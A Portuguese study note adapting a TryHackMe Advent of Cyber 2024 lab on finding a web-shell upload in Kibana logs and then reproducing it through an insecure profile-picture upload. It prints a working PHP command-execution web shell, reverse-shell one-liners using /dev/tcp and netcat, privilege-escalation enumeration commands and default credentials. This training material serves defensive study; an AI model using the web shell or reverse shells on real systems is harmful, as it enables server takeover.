---
tipo: curso
notion_id: 1c3b843c69aa81b2bd2bd02417a9b8de
fonte_url: https://app.notion.com/p/1c3b843c69aa81b2bd2bd02417a9b8de
titulo_original: '3'
caminho_original:
- GDS Defence
- Cursos
- Advent of Cyber 2024
- Desafios
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.939Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/pratica
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Advent of Cyber 2024/Desafios/3 1c3b843c69aa81b2bd2bd02417a9b8de.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Advent of Cyber 2024
modulo: Aulas e materiais
---
# Advent of Cyber 2024 - 3

[[14 - Red Team e avaliação de segurança/Cursos/Advent of Cyber 2024/00 - Curso - Advent of Cyber 2024#Aulas e materiais|Advent of Cyber 2024]]

Nome: Even if I wanted to go, their vulnerabilities wouldn't allow it.
Team: Purple

# The Story

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731420330182.png)

O desafio de hoje no Advent of Cyber (AoC) segue uma série de eventos infelizes para o Glitch. Aqui está um trecho que contextualiza a tarefa de hoje:

Tarde de Natal, uma sensação peculiar,
Algo esquecido ao teto olhar.
Levantou-se da cama para verificar,
Na parede uma nota: "Dois dias! InsnowSec".

Com um clique e um digitar, hotel e bilhetes garantiu,
E ao som dos grilos, para a cama voltou e dormiu.
Com malas na mão, chegou ao Frosty Pines,
"Para a conferência, siga os sinais".

Pronto estava o Glitch, mas um susto tomou,
Uma vulnerabilidade RCE no site encontrou?!?
Explorou rapidamente e relatou o ocorrido,
Mas o transporte chegou antes que tivesse enviado.

No SOC do Frosty Pines, um alerta apareceu,
Parecia grave, um especialista se mexeu.
A solicitação vinha de um quarto, mas qual seria?
Os logs salvaram o dia, era o quarto do... Glitch.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1730310037301.png)

Nesta tarefa, abordaremos como a equipe do SOC e seu especialista descobriram o ocorrido (**Operation Blue**) e como o Glitch conseguiu acessar o site inicialmente (**Operation Red**). Vamos começar!

### **Objetivos de Aprendizado**

- Aprender sobre **Log analysis** e ferramentas como **ELK**.
- Entender como usar **KQL** para investigar logs no **ELK**.
- Conhecer sobre **RCE (Remote Code Execution)** e como isso pode ser feito via upload de arquivos inseguros.

### **Conectando à Máquina**

Antes de continuar, revise as perguntas no cartão de conexão abaixo:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731423722811.png)

Clique no botão **"Start Machine"** abaixo para iniciar a máquina virtual para a prática. A VM pode levar até 5 minutos para estar acessível.

### **OPERATION BLUE**

Nesta seção, analisaremos as ferramentas e o conhecimento necessário para o segmento azul, ou seja, a investigação do ataque em si usando ferramentas que permitem a análise de logs.

### **Análise de Logs & Introdução ao ELK**

A análise de logs é essencial para o trabalho de **blue-team**, como você já deve ter descoberto durante este Advent of Cyber.

A análise de logs pode se tornar rapidamente algo avassalador, especialmente com múltiplos dispositivos e serviços. O **ELK** (Elasticsearch, Logstash e Kibana) combina ferramentas de análise e processamento de dados para tornar a análise de logs muito mais gerenciável, agregando logs de diversas fontes em um único lugar centralizado.

A primeira parte da tarefa de hoje é investigar o ataque no sistema de gerenciamento do Hotel Frosty Pines para entender como ele se apresenta para um **blue-teamer**. Depois, você testará suas habilidades ao recriar o ataque.

### **Usando o ELK**

Ao carregar a URL `http://MACHINE_IP:5601` no navegador do seu **AttackBox**, você verá a página inicial do **ELK**.

Para a tarefa de hoje, usaremos a interface **Discover** do Kibana para revisar os logs do **Apache2**. Acesse clicando nas três linhas no canto superior esquerdo para abrir o menu lateral. Em seguida, sob o cabeçalho **Analytics**, clique em **Discover**.

![](https://assets.tryhackme.com/additional/aoc2024/blue/1.gif)

Precisaremos selecionar a coleção relevante para nós. Uma coleção é um grupo de logs. Para esta etapa da **Operation Blue**, revisaremos os logs presentes na coleção **"wareville-rails"**. Para selecionar esta coleção, clique no menu suspenso no lado esquerdo da exibição.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731407486561.png)

**Selecionando o padrão de índice "wareville-rails" no ELK.**

Depois de fazer isso, você verá uma tela dizendo: "No results match your search criteria". Isso ocorre porque nenhum log foi ingerido nos últimos 15 minutos. Não entre em pânico; discutiremos como alterar isso em breve.

![](https://assets.tryhackme.com/additional/aoc2024/blue/2.png)

**Abrindo a página Discover do Kibana, após selecionar a coleção que desejamos usar. Note aqui que nenhum log é exibido porque o intervalo de tempo está configurado para os últimos 15 minutos.**

Para alterar a data e hora, clique no texto localizado no lado direito da caixa com o ícone de calendário. Selecione "Absolute" no menu suspenso, onde você pode agora selecionar a data e hora de início. Em seguida, clique no texto no lado direito da seta para repetir o processo para a data e hora de término.

Para a coleção **WareVille Rails**, precisaremos definir o horário de início para **1º de outubro de 2024 às 00:00:00** e o horário de término para **1º de outubro às 23:30:00**.

![](https://assets.tryhackme.com/additional/aoc2024/gifs/newelastic.gif)

![](https://assets.tryhackme.com/additional/aoc2024/blue/4.png)

1. **Search Bar:** Here, we can place our search queries using KQL
2. **Index Pattern:** An index pattern is a collection of logs. This can be from a specific host or, for example, multiple hosts with a similar purpose (such as multiple web servers). In this case, the index pattern is all logs relating to "wareville-rails"
3. **Fields:** This pane shows us the fields that Elasticsearch has parsed from the logs. For example, timestamp, response type, and IP address.
4. **Timeline:** This visualisation displays the event count over a period of time
5. **Documents (Logs):** These entries are the specific entries in the log file
6. **Time Filter:** We can use this to narrow down a specific time frame (absolute). Alternatively, we can search for logs based on relativity. I.e. "Last 7 days".

### **Kibana Query Language (KQL)**

O **KQL (Kibana Query Language)** é uma linguagem fácil de usar para pesquisar documentos por valores. Por exemplo, pode-se consultar se um valor dentro de um campo existe ou corresponde a um valor específico. Se você está familiarizado com o **SPL (Search Processing Language)** do Splunk, o KQL funciona de maneira semelhante.

Por exemplo, uma consulta para buscar todos os documentos contendo um endereço IP específico pode ser escrita assim:

**`ip.address: "10.10.10.10"`**

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731420515473.png)

---

### **Consultas com Lucene**

O Kibana também permite o uso de consultas com **Lucene**, uma linguagem avançada que suporta termos aproximados (fuzzy terms), expressões regulares, entre outros. Contudo, para a tarefa de hoje, utilizaremos o **KQL**, que já está habilitado por padrão.

---

### **Mini-Cheatsheet de Sintaxe do KQL**

| **Sintaxe** | **Descrição** | **Exemplo** |
| --- | --- | --- |
| `" "` | As aspas são usadas para buscar valores exatos nos documentos. | `"TryHackMe"` |
| `*` | O asterisco indica um **coringa**, buscando correspondências semelhantes. | `United*` (retorna `United Kingdom` e `United States`) |
| `OR` | Operador lógico usado para exibir documentos contendo **qualquer** dos valores. | `"United Kingdom" OR "England"` |
| `AND` | Operador lógico usado para exibir documentos contendo **ambos** os valores. | `"Ben" AND "25"` |
| `:` | Busca por valores em um campo específico do documento. | `ip.address: "10.10.10.10"` |

Essas consultas tornam a análise de logs muito mais eficiente e ajudam a filtrar grandes quantidades de dados. Experimente usar essas ferramentas para refinar suas buscas no Kibana.

## **Investigando um Ataque Web com o ELK**

### **Cenário**

Graças às nossas capacidades avançadas de detecção de intrusões, nossos sistemas alertaram a equipe do **SOC** sobre um **web shell** sendo carregado na plataforma de reservas **WareVille Rails** no dia **1º de outubro de 2024**. Nossa tarefa é revisar os logs do servidor web para determinar como o invasor conseguiu realizar esse ataque.

Se você quiser acompanhar a investigação, certifique-se de selecionar a coleção **"wareville-rails"** no ELK, conforme mostrado:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731408967537.png)

Para investigar este cenário, precisamos ajustar o filtro de tempo no Kibana para exibir os eventos do dia do ataque. Siga os passos abaixo para configurar o intervalo de tempo corretamente:

1. **Abra o Kibana**: Acesse a interface do ELK pelo navegador em `http://MACHINE_IP:5601`.
2. **Acesse o Filtro de Tempo**:
    - Na parte superior direita da interface do Kibana, clique no ícone do **calendário** ou na área onde o intervalo de tempo atual é exibido.
3. **Configure o Intervalo de Tempo**:
    - No menu suspenso que aparece, selecione a opção **"Absolute"**.
    - Insira os seguintes valores:
        - **Data e hora de início**: `Oct 1, 2024 @ 00:00:00.000`
        - **Data e hora de término**: `Oct 2, 2024 @ 00:00:00.000`
4. **Aplique o Filtro**:
    - Clique no botão **"Update"** ou equivalente para confirmar o novo intervalo de tempo.

---

Após definir esse intervalo, o Kibana exibirá todos os eventos registrados entre as datas especificadas. Agora, você poderá começar a analisar os logs para identificar atividades relacionadas ao ataque, como o upload do **web shell** e outras ações realizadas pelo invasor.

![](https://assets.tryhackme.com/additional/aoc2024/blue/6.png)

You will see the logs have now populated within the display. Please note that the quantity of entries (hits) in this task may differ to the amount on the practical VM.

![](https://assets.tryhackme.com/additional/aoc2024/blue/7.png)

Agora você verá que os logs foram carregados na tela. Observe que a quantidade de entradas (hits) exibida nesta tarefa pode diferir da quantidade apresentada na máquina prática (VM).

Isso ocorre porque o número de eventos registrados depende do ambiente específico e do período selecionado. Certifique-se de estar visualizando os logs corretos com base no intervalo de tempo definido anteriormente.

Se necessário, utilize filtros adicionais para refinar ainda mais sua análise e se concentrar apenas nos logs relevantes para o ataque investigado.

![](https://assets.tryhackme.com/additional/aoc2024/blue/8.gif)

Para remover os filtros aplicados, basta clicar no ícone **"x"** ao lado do filtro, localizado logo abaixo da barra de pesquisa no Kibana.

Essa ação limpará o filtro específico, permitindo que você retorne à visualização de todos os logs dentro do intervalo de tempo selecionado. Use essa funcionalidade sempre que precisar ajustar sua análise ou explorar outros dados nos logs.

![](https://assets.tryhackme.com/additional/aoc2024/blue/9.png)

Nesta investigação, vamos analisar a atividade do endereço IP **10.9.98.230**. Para isso, siga os passos abaixo:

1. **Identifique os IPs Ativos**:
    - No Kibana, localize o campo **"clientip"** (ou equivalente) na lista de campos disponíveis no lado esquerdo da interface.
2. **Visualize os IPs mais Ativos**:
    - Clique no campo **"clientip"** para exibir os endereços IP que possuem o maior número de ocorrências nos logs. Isso permite identificar rapidamente quais IPs geraram mais tráfego ou realizaram mais ações durante o intervalo de tempo analisado.
3. **Filtre pelo IP Específico**:
    - Clique no ícone de **"+"** ao lado do IP **10.9.98.230**. Isso adicionará um filtro para exibir apenas os logs relacionados a esse endereço IP.

Agora que você restringiu os logs para as atividades relacionadas ao **10.9.98.230**, poderá examinar os detalhes dessas solicitações para entender o comportamento desse cliente e determinar seu papel no ataque.

![](https://assets.tryhackme.com/additional/aoc2024/blue/10.png)

Utilizando a linha do tempo na parte superior da interface do Kibana, podemos observar que houve muita atividade do endereço IP **10.9.98.230** entre **11:30:00** e **11:35:00**. Esse intervalo de tempo é um excelente ponto de partida para nossa análise.

![](https://assets.tryhackme.com/additional/aoc2024/blue/11.png)

Cada log pode ser expandido clicando no ícone **">"**, localizado à esquerda de cada registro/documento na interface do Kibana. Isso permitirá visualizar detalhes adicionais sobre a solicitação.

![](https://assets.tryhackme.com/additional/aoc2024/blue/12.gif)

Após uma análise detalhada, alguns logs chamam a atenção. No campo **request**, podemos observar que um arquivo chamado **"shell.php"** foi acessado. Junto a isso, vemos que foram utilizados os parâmetros **"c"** e **"d"**, que contêm comandos.

![](https://assets.tryhackme.com/additional/aoc2024/blue/13.png)

Agora que temos uma pista inicial, podemos utilizar uma consulta de busca para localizar todos os logs que contenham **"shell.php"**. Siga os passos abaixo para realizar essa pesquisa:

1. **Acesse a Barra de Pesquisa:**
    - Na parte superior da interface do Kibana, localize a barra de pesquisa.
2. **Digite a Consulta:**
    - Insira a seguinte consulta para buscar ocorrências de **"shell.php"** no campo **message**:
        
        ```
        message: "shell.php"
        ```
        
3. **Execute a Busca:**
    - Pressione **Enter** ou clique no botão de pesquisa para aplicar a consulta.
4. **Analise os Resultados:**
    - Os logs exibidos agora serão filtrados para mostrar apenas as entradas que contêm **"shell.php"** no campo **message**.
    - Expanda os registros relevantes clicando no ícone **">"** ao lado de cada log.

![](https://assets.tryhackme.com/additional/aoc2024/blue/14.png)

### **Operation Red**

Na **Operation Red**, abordaremos o ataque em si e como ele foi realizado. Exploraremos vulnerabilidades comuns, como **RCE**, causadas por upload inseguro de arquivos.

### **Por Que Os Websites Permitem Uploads de Arquivos**

Uploads de arquivos estão presentes em muitos sites, e por boas razões. Os usuários frequentemente precisam carregar arquivos como fotos de perfil, faturas ou outros documentos para atualizar suas contas, enviar recibos ou enviar formulários de solicitação. Esses recursos tornam a experiência do usuário mais fluida e eficiente.

No entanto, embora seja conveniente, isso também cria riscos significativos caso os uploads de arquivos não sejam tratados adequadamente. Se não forem devidamente protegidos, essa funcionalidade pode abrir diversas vulnerabilidades que atacantes podem explorar.

---

### **Vulnerabilidades em Upload de Arquivos**

Uploads de arquivos estão presentes em muitos sites por boas razões. Os usuários frequentemente precisam fazer upload de arquivos como fotos de perfil, faturas ou outros documentos para atualizar suas contas, enviar recibos ou enviar formulários. Esses recursos tornam a experiência do usuário mais fluida e eficiente. No entanto, embora seja conveniente, isso também cria um risco significativo caso os uploads de arquivos não sejam devidamente protegidos. Se mal configurada, essa funcionalidade pode abrir portas para várias vulnerabilidades que os atacantes podem explorar.

### **Tipos de Vulnerabilidades de Upload de Arquivo**

- **RCE (Remote Code Execution)**: Upload de um script que o servidor executa, dando ao atacante controle sobre ele.
- **XSS (Cross-Site Scripting)**: Upload de um arquivo HTML que contém código XSS para roubar cookies ou executar scripts maliciosos.

Esses problemas podem ocorrer se o site não validar adequadamente os arquivos enviados.

---

### **Por que Uploads de Arquivos Sem Restrições São Perigosos?**

Uploads de arquivos sem restrições podem ser especialmente perigosos, pois permitem que um invasor envie qualquer tipo de arquivo. Se o conteúdo do arquivo não for devidamente validado, como aceitar apenas formatos específicos como **PNG** ou **JPG**, um invasor pode carregar um script malicioso, como um arquivo **PHP** ou executável, que o servidor pode processar e executar. Isso pode levar à execução de código no servidor, permitindo que os atacantes assumam o controle do sistema.

Exemplos de abuso de uploads sem restrição incluem:

- Enviar um script para execução pelo servidor, levando a **RCE**.
- Enviar um arquivo de imagem malicioso que explora uma vulnerabilidade ao ser processado pelo servidor.
- Enviar um **web shell** e acessá-lo diretamente via navegador.

---

### **Uso de Credenciais Fracas**

Uma das formas mais fáceis de um invasor comprometer sistemas é por meio de credenciais fracas ou padrões. Isso pode ser uma porta aberta para acesso não autorizado. Credenciais padrão frequentemente são encontradas em sistemas onde os administradores não alteraram os detalhes de login iniciais fornecidos durante a configuração. Para os atacantes, testar algumas combinações comuns de nome de usuário e senha pode ser o suficiente para obter acesso.

**Exemplos de credenciais padrão:**

| Nome de Usuário | Senha |
| --- | --- |
| admin | admin |
| administrator | administrator |
| admin@domainname | admin |
| guest | guest |

Os atacantes podem usar ferramentas ou tentar essas credenciais manualmente, muitas vezes com sucesso.

### **O que é RCE (Remote Code Execution)?**

**Remote Code Execution (RCE)** ocorre quando um invasor encontra uma maneira de executar seu próprio código em um sistema. Essa é uma vulnerabilidade altamente perigosa, pois pode permitir que o invasor:

- Assuma o controle do sistema.
- Exfiltre dados sensíveis.
- Comprometa outros sistemas conectados.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1730310085341.png)

### **O que é um Web Shell?**

Um **web shell** é um script que os atacantes carregam em um servidor vulnerável, fornecendo controle remoto sobre ele. Uma vez instalado, os atacantes podem:

- Executar comandos no servidor.
- Manipular arquivos.
- Usar o servidor para lançar ataques em outros sistemas.

Os atacantes podem usar um **web shell** para:

- Executar comandos diretamente no servidor.
- Mover-se lateralmente na rede.
- Baixar dados sensíveis ou acessar outros serviços.

Em alguns casos, os invasores podem usar um **reverse shell** para estabelecer uma conexão direta com seu sistema, permitindo controle remoto mais robusto. Após esse nível de acesso, eles podem tentar **escalar privilégios** para obter controle total, como acesso de root ou movimentação na rede.

### **Explorando um RCE via Upload de Arquivo**

Agora vamos passar pelo processo de como essa vulnerabilidade pode ser explorada. Primeiro, é necessário criar um arquivo malicioso que permitirá a execução remota de código ao ser carregado.

**Exemplo de arquivo PHP para explorar a vulnerabilidade:**

```html
<html><body><form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>"><input type="text" name="command" autofocus id="command" size="50"><input type="submit" value="Execute"></form><pre><?php
    if(isset($_GET['command']))
    {
        system($_GET['command'] . ' 2>&1');
    }
?>
</pre></body></html>
```

O script acima, quando acessado, exibe um campo de entrada. Tudo o que for digitado nesse campo será executado pelo sistema operacional subjacente usando a função `system()` do PHP, e o resultado será exibido ao usuário. Esse é o arquivo perfeito para carregar em um sistema de reserva ferroviária vulnerável.

O ponto vulnerável está na funcionalidade de upload de imagem de perfil. Para explorá-lo:

1. Acesse a página de atualização de foto de perfil.
    
    ![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1728053142390.png)
    
2. Em vez de carregar uma nova imagem, envie o script malicioso **shell.php** como sua foto de perfil.
    
    ![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1728053158718.png)
    

Após o upload, o arquivo será armazenado no diretório `/admin/assets/img/profile/`. Ele pode ser acessado diretamente através da URL:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1728053358466.png)

Após o upload, o arquivo será armazenado no diretório `/admin/assets/img/profile/`. Ele pode ser acessado diretamente através da URL:

```html
http://<ip-address-or-localhost>/<projectname>/admin/assets/img/profile/shell.php
```

Ao acessar esta URL, você verá o código malicioso em ação. Agora é possível executar comandos diretamente no sistema operacional usando o campo de entrada.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/6228f0d4ca8e57005149c3e3/room-content/6228f0d4ca8e57005149c3e3-1728053358453.png)

### **Próximos Passos**

Depois de explorar a vulnerabilidade e obter acesso ao sistema, os próximos passos dependem de:

- **Seus objetivos:** Exfiltrar dados? Escalar privilégios?
- **Misconfigurações no sistema:** Elas podem determinar o que é possível fazer.

Aqui estão alguns comandos úteis para explorar o sistema Linux comprometido:

| Comando | Uso |
| --- | --- |
| `ls` | Lista os arquivos/diretórios no diretório atual. |
| `cat` | Exibe o conteúdo de arquivos. |
| `pwd` | Mostra o diretório atual. |
| `whoami` | Exibe o usuário atual. |
| `hostname` | Nome do sistema e seu papel na rede. |
| `uname -a` | Mostra informações do sistema, como o kernel e o OS. |
| `id` | Mostra os grupos atribuídos ao usuário atual. |
| `ifconfig` | Informações sobre a configuração de rede. |
| `bash -i >& /dev/tcp/<ip>/<port>` | Inicia um **reverse shell** via Bash. |
| `nc -e /bin/sh <ip> <port>` | Inicia um **reverse shell** via Netcat. |
| `find / -perm -4000 -type f` | Localiza arquivos SUID para possíveis tentativas de escalonamento. |
| `find / -writable -type f` | Localiza arquivos graváveis para possíveis exploits. |

### **Tarefa Prática**

- Use o Kibana em `http://MACHINE_IP:5601` para investigar o ataque e responder às perguntas do segmento azul.
- Recrie o ataque no site Frosty Pines Resort em `http://frostypines.thm`, identifique o elemento vulnerável e responda às perguntas do segmento vermelho.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731408603792.png)

The date and time that you will need to use when reviewing logs will be **between 11:30 and 12:00 on October 3rd 2024.**

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5de96d9ca744773ea7ef8c00/room-content/5de96d9ca744773ea7ef8c00-1731406589164.png)

Certifique-se de adicionar `frostypines.thm` ao arquivo **hosts** no **AttackBox**:

```bash
echo "MACHINE_IP frostypines.thm" >> /etc/hosts
```

### Para responder às perguntas, siga os passos abaixo no Kibana e no ambiente prático:

---

### **BLUE: Where was the web shell uploaded to?**

1. **Analisar os logs no Kibana:**
    - Pesquise por `"shell.php"` na barra de busca:
        
        ```
        message: "shell.php"
        ```
        
    - Expanda os logs relevantes.
    - Verifique o campo **request** ou outro campo que indique o caminho do arquivo.
    - O caminho completo onde o **web shell** foi carregado será exibido em um formato como:
        
        ```bash
        /diretorio/subdiretorio/arquivo.php
        ```
        
    - Insira a resposta no formato solicitado.

---

### **BLUE: What IP address accessed the web shell?**

1. **Filtrar por atividades relacionadas ao web shell:**
    - Ainda nos logs do Kibana, verifique o campo **clientip** nos logs que mencionam **"shell.php"**.
    - Identifique o endereço IP que acessou o **web shell**.
    - O endereço será algo como:
        
        ```markdown
        **.**.**.**
        ```
        

---

### **RED: What is the contents of the flag.txt?**

1. **Acesse a aplicação web prática:**
    - Vá até o site vulnerável no endereço fornecido (`http://frostypines.thm`).
    - Localize o diretório onde o web shell foi carregado.
    - Acesse o **web shell** e execute comandos para explorar o servidor:
        - Use o comando para localizar o arquivo `flag.txt`:
            
            ```bash
            find / -name flag.txt
            ```
            
        - Quando localizar o arquivo, leia o conteúdo com o comando:
            
            ```bash
            cat /caminho/completo/para/flag.txt
            ```
            
    - O conteúdo da flag estará no formato:
        
        ```markdown
        ***{***************}
        ```
        

---

### Insira as Respostas:

- **BLUE (Web shell location):** `/diretorio/subdiretorio/arquivo.php`
- **BLUE (IP address):** `*.**.**.**`
- **RED (Flag contents):** `**{***************}`
